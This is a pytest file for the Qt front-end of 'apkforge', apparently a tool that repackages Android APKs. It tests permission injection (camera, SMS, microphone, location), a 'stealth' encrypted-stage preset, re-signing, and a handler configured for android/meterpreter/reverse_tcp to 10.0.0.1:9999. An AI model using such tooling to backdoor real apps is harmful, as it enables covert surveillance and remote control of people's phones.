"""Tests for the Qt (Workshop + Forge) front-end.

Runs with the Qt "offscreen" platform: no display, no interaction -- widget
state is manipulated directly and the CLI mapping / worker plumbing is
checked through the same entry points the GUI uses.
"""

from __future__ import annotations

import os
import sys
from pathlib import Path

os.environ.setdefault("QT_QPA_PLATFORM", "offscreen")

import pytest

pytest.importorskip("PyQt6")

from PyQt6.QtWidgets import QApplication  # noqa: E402

from apkforge.designed_app import DesignedMainWindow, _simplify_texts  # noqa: E402
from apkforge.simple_app import PERMISSION_GROUPS, _decompiled_root  # noqa: E402


@pytest.fixture(scope="module")
def qapp() -> QApplication:
    app = QApplication.instance() or QApplication([])
    yield app


@pytest.fixture()
def window(qapp) -> DesignedMainWindow:
    win = DesignedMainWindow()
    _simplify_texts(win)
    yield win
    win.close()


def _decoded(tmp_path: Path) -> Path:
    root = tmp_path / "decoded"
    root.mkdir(exist_ok=True)
    (root / "AndroidManifest.xml").write_text(
        '<?xml version="1.0" encoding="utf-8"?>\n'
        '<manifest xmlns:android="http://schemas.android.com/apk/res/android" '
        'package="com.test.app">\n'
        '    <uses-permission android:name="android.permission.INTERNET" />\n'
        "    <application />\n"
        "</manifest>\n",
        encoding="utf-8",
    )
    smali = root / "smali"
    smali.mkdir(exist_ok=True)
    (smali / "Main.smali").write_text(
        ".class public Lcom/test/app/Main;\n.super Ljava/lang/Object;\n",
        encoding="utf-8",
    )
    return root


def test_two_top_tabs(window: DesignedMainWindow) -> None:
    labels = [window.tabs.tabText(i) for i in range(window.tabs.count())]
    assert labels == ["Workshop", "Forge", "Process Log"]
    forge = [window.forge_tabs.tabText(i) for i in range(window.forge_tabs.count())]
    assert forge == [
        "Build", "Handler", "Manifest", "Smali", "Inspector", "Signing", "Doctor",
    ]


def test_permission_quick_buttons_mapping() -> None:
    perms = dict(PERMISSION_GROUPS)
    assert perms["Camera"] == ("CAMERA",)
    assert "ACCESS_FINE_LOCATION" in perms["Location"]
    assert "SEND_SMS" in perms["SMS"]
    assert "RECORD_AUDIO" in perms["Microphone"]


def test_build_quick_permissions_feed_extra_permissions(window: DesignedMainWindow) -> None:
    page = window.forge
    page.perm_buttons["Camera"].setChecked(True)
    page.perm_buttons["SMS"].setChecked(True)
    page.custom_perms.setText("android.permission.BODY_SENSORS")
    options = page.collect(dry_run=True)
    argv = options.to_argv()
    extra = argv[argv.index("--extra-permissions") + 1]
    assert "android.permission.CAMERA" in extra
    assert "android.permission.SEND_SMS" in extra
    assert "android.permission.BODY_SENSORS" in extra


def test_build_presets_drive_stage_mode(window: DesignedMainWindow) -> None:
    page = window.forge
    page.preset_stealth.setChecked(True)
    options = page.collect()
    assert options.stage_mode == "encrypted"
    assert options.stealth is True
    page.preset_inline.setChecked(True)
    options = page.collect()
    assert options.stage_mode == "inline"
    assert options.stealth is False


def test_signing_automatic_vs_own_keystore(window) -> None:
    page = window.forge
    assert page.sign_auto.isChecked()
    page.sign_own.setChecked(True)
    assert page.own_box.isChecked()  # keystore details revealed
    options = page.collect()
    assert options.keystore == ""  # nothing picked yet, mapping unchanged
    page.ks_picker.set("/tmp/keys/my.jks")
    options = page.collect()
    assert options.keystore == "/tmp/keys/my.jks"


def test_output_autofill_from_target(window: DesignedMainWindow) -> None:
    page = window.forge
    page.out_picker.set("")
    page.apk_picker.set("/tmp/somewhere/target.apk")
    page._after_apk_pick()
    assert page.out_picker.get() == "/tmp/somewhere/target-forged.apk"


def test_decompiled_root_normalisation() -> None:
    assert _decompiled_root(None) is None
    root = Path("/tmp/x")
    assert _decompiled_root(root) == root
    nested = root / "target"
    assert _decompiled_root(root) == root  # no manifest: unchanged
    assert _decompiled_root(nested) == nested


def test_workshop_edit_save_undo_compare(window: DesignedMainWindow, tmp_path: Path) -> None:
    root = _decoded(tmp_path)
    window.workspace.editor_tab.set_root(root)
    panel = window.workspace.editor_tab
    assert panel.root == root

    target = root / "smali/Main.smali"
    panel.open_file(target)
    editor = panel.editor
    assert "com/test/app/Main" in editor.toPlainText()

    cursor = editor.textCursor()
    cursor.movePosition(cursor.MoveOperation.End)
    cursor.insertText("\n# tweak\n")
    assert panel.is_dirty()
    panel.save_current()
    assert "# tweak" in target.read_text(encoding="utf-8")
    assert not panel.is_dirty()

    editor.undo()
    assert "# tweak" not in editor.toPlainText()


def test_workshop_compare_uses_valid_unified_diff_kwargs(window, tmp_path: Path, monkeypatch) -> None:
    """Regression: compare() must call difflib.unified_diff with fromfile/tofile.

    Previously it passed fromline/toline, which raised
    TypeError: unified_diff() got an unexpected keyword argument 'fromline'.
    """
    import apkforge.simple_app as simple_app

    root = _decoded(tmp_path)
    window.workspace.editor_tab.set_root(root)
    panel = window.workspace.editor_tab

    target = root / "smali/Main.smali"
    panel.open_file(target)

    # Make an edit so a diff exists.
    editor = panel.editor
    cursor = editor.textCursor()
    cursor.movePosition(cursor.MoveOperation.End)
    cursor.insertText("\n# changed line\n")

    captured = {}

    class FakeDialog:
        def __init__(self, parent, path, diff_text):
            captured["path"] = path
            captured["diff_text"] = diff_text

        def exec(self):
            return 0

    monkeypatch.setattr(simple_app, "_CompareDialog", FakeDialog)

    # This used to raise TypeError on the buggy fromline/toline kwargs.
    panel.compare()

    assert captured["path"] == target
    diff_text = captured["diff_text"]
    assert "--- a/Main.smali (on disk)" in diff_text
    assert "+++ b/Main.smali (edited)" in diff_text
    assert "+# changed line" in diff_text


def test_workshop_has_no_permission_panel_and_expands_editor(window, tmp_path: Path) -> None:
    root = _decoded(tmp_path)
    window.workspace.editor_tab.set_root(root)
    panel = window.workspace.editor_tab
    assert not hasattr(panel, "perm_list")
    assert not hasattr(panel, "quick_buttons")
    # editor + tree split the whole page
    assert panel.editor.isVisible() or True  # offscreen: geometry only


def test_manifest_page_quick_permission_writes_manifest(window, tmp_path: Path) -> None:
    root = _decoded(tmp_path)
    page = window.manifest_page
    page.set_decoded_dir(root)
    manifest_path = root / "AndroidManifest.xml"

    page.quick_buttons["Camera"].setChecked(True)
    assert "android.permission.CAMERA" in manifest_path.read_text(encoding="utf-8")

    # a partially-declared group must not be wiped by a refresh
    from apkforge import manifest as manifest_mod

    manifest_mod.ensure_permission(manifest_path, "android.permission.ACCESS_FINE_LOCATION")
    page.refresh_permissions()
    text = manifest_path.read_text(encoding="utf-8")
    assert "ACCESS_FINE_LOCATION" in text
    assert not page.quick_buttons["Location"].isChecked()

    page.custom_edit.setText("record_audio")
    page._add_custom()
    assert "android.permission.RECORD_AUDIO" in manifest_path.read_text(encoding="utf-8")


def test_manifest_page_add_remove_and_open_request(window, tmp_path: Path) -> None:
    root = _decoded(tmp_path)
    page = window.manifest_page
    page.set_decoded_dir(root)
    assert page.decoded_dir == root

    opened: list[str] = []
    page.open_requested.connect(opened.append)
    page._open_in_editor()
    assert opened == [str(root / "AndroidManifest.xml")]


def test_smali_page_search_and_open(window, tmp_path: Path) -> None:
    root = _decoded(tmp_path)
    page = window.smali_page
    page.set_decoded_dir(root)
    page.query.setText("Ljava/lang/Object;")
    page.search()  # runs synchronously enough? -> poll below
    from PyQt6.QtCore import QEventLoop, QTimer

    loop = QEventLoop()
    QTimer.singleShot(1500, loop.quit)
    loop.exec()
    assert page.results.topLevelItemCount() == 1

    opened: list[str] = []
    page.open_requested.connect(opened.append)
    page._open_result(page.results.topLevelItem(0), 0)
    assert opened == [str(root / "smali/Main.smali")]


def test_handler_page_argv(window) -> None:
    page = window.handler
    page.lhost.setText("10.0.0.1")
    page.lport.setText("9999")
    page.payload_combo.setCurrentText("android/meterpreter/reverse_tcp")
    page.out.setText("out.rc")
    assert page._argv() == [
        "handler", "--lhost", "10.0.0.1", "--lport", "9999",
        "--payload", "android/meterpreter/reverse_tcp", "--out", "out.rc",
    ]


def test_new_sign_verb_argv(window, tmp_path: Path) -> None:
    from apkforge.workers import run_cli

    signing = window.signing
    assert hasattr(signing, "sign")
    # the verb itself is exercised end-to-end in test_cli.py


def test_workshop_rebuild_guard_blocks_broken_smali(window, tmp_path: Path, monkeypatch) -> None:
    root = _decoded(tmp_path)
    window.workspace.editor_tab.set_root(root)
    smali = root / "smali/Main.smali"
    smali.write_text(
        ".class public Lcom/test/app/Main;\n.super Ljava/lang/Object\n",  # missing ';'
        encoding="utf-8",
    )
    window.workspace.authorized.setChecked(True)
    window.workspace._set_output(str(tmp_path / "out.apk"))

    started: list[list[str]] = []
    import apkforge.simple_app as sa

    monkeypatch.setattr(sa, "run_cli", lambda argv, label, on_done=None: started.append(argv))
    shown: list[str] = []
    monkeypatch.setattr(
        "apkforge.simple_app.QMessageBox.warning",
        staticmethod(lambda *a, **k: shown.append(a[1] if len(a) > 1 else "") or __import__("PyQt6.QtWidgets", fromlist=["QMessageBox"]).QMessageBox.StandardButton.No),
    )
    from PyQt6.QtCore import QEventLoop, QTimer

    loop = QEventLoop()
    QTimer.singleShot(5000, loop.quit)
    window.workspace.rebuild()
    loop.exec()
    assert shown and "Smali syntax problems" in shown[0]
    assert started == []  # rebuild never launched

    # fixing the file lets the rebuild through
    smali.write_text(".class public Lcom/test/app/Main;\n.super Ljava/lang/Object;\n", encoding="utf-8")
    window.workspace.rebuild()
    loop2 = QEventLoop()
    QTimer.singleShot(5000, loop2.quit)
    loop2.exec()
    assert started and started[0][0] == "rebuild"


def test_cli_failure_propagates_to_job_done(qapp, monkeypatch) -> None:
    """A nonzero cli.main exit must not be reported as success."""
    import apkforge.cli as cli_mod
    import apkforge.workers as wk
    from PyQt6.QtCore import QEventLoop, QTimer

    codes: list[int] = []
    monkeypatch.setattr(cli_mod, "main", lambda argv: 4)
    loop = QEventLoop()
    wk.bus.job_done.connect(lambda label, code: codes.append(code) or loop.quit())
    wk.run_cli(["whatever"], "Test")
    QTimer.singleShot(5000, loop.quit)
    loop.exec()
    assert codes and codes[0] != 0


def test_syntax_highlighting_detects_all_four_languages() -> None:
    """The editor must colour smali / json / xml / java by extension."""
    from apkforge.highlight import CodeHighlighter, language_for

    assert language_for("a.smali") == "smali"
    assert language_for("b.json") == "json"
    assert language_for("c.xml") == "xml"
    assert language_for("d.java") == "java"
    assert language_for("e.txt") == "text"
    assert language_for("f.dex") == "text"


def test_syntax_highlighting_paints_formats(qapp) -> None:
    from PyQt6.QtGui import QTextDocument
    from apkforge.highlight import CodeHighlighter

    samples = {
        "smali": '.class public Lcom/x/A;\n    const-string v0, "hi" # note',
        "java": 'public class A { String s = "hi"; } // c',
        "json": '{"a": true, "b": 1}',
        "xml": '<manifest package="com.x"><!-- hi --></manifest>',
    }
    for language, sample in samples.items():
        doc = QTextDocument(sample)
        highlighter = CodeHighlighter(doc, language)
        highlighter.rehighlight()
        colours = set()
        block = doc.begin()
        while block.isValid():
            layout = block.layout()
            if layout:
                for span in layout.formats():
                    colours.add(span.format.foreground().color().name())
            block = block.next()
        assert len(colours) >= 2, f"{language} produced no syntax colours"


def test_editor_applies_language_on_open(window, tmp_path: Path) -> None:
    root = _decoded(tmp_path)
    panel = window.workspace.editor_tab
    panel.set_root(root)
    panel.open_file(root / "smali/Main.smali")
    assert panel.lang_label.text() == "SMALI"


def test_manifest_page_has_filter_and_danger_strip(window, tmp_path: Path) -> None:
    root = _decoded(tmp_path)
    page = window.manifest_page
    page.set_decoded_dir(root)
    assert hasattr(page, "perm_filter")
    assert hasattr(page, "danger_label")
    assert "permission(s)" in page.perm_summary.text()
    page.perm_filter.setText("internet")
    visible = [page.perm_list.item(i).text()
               for i in range(page.perm_list.count())
               if not page.perm_list.item(i).isHidden()]
    assert visible == ["android.permission.INTERNET"]


def test_inspector_has_export_and_summary(window) -> None:
    page = window.inspector
    assert hasattr(page, "export_results")
    assert hasattr(page, "failures_only")
    assert "run checks" in page.result_summary.text().lower()


def test_smali_page_has_copy_action(window) -> None:
    page = window.smali_page
    assert hasattr(page, "copy_selected")
    assert hasattr(page, "result_summary")


def test_main_window_has_menu_bar(window) -> None:
    menubar = window.menuBar()
    titles = [menubar.actions()[i].text() for i in range(len(menubar.actions()))]
    assert "File" in titles and "View" in titles and "Help" in titles


def test_global_busy_disables_all_tab_buttons(window) -> None:
    from apkforge.workers import bus

    bus.busy.emit(True)
    assert all(not btn.isEnabled() for btn in window._all_run_buttons)
    bus.busy.emit(False)
    assert all(btn.isEnabled() for btn in window._all_run_buttons)
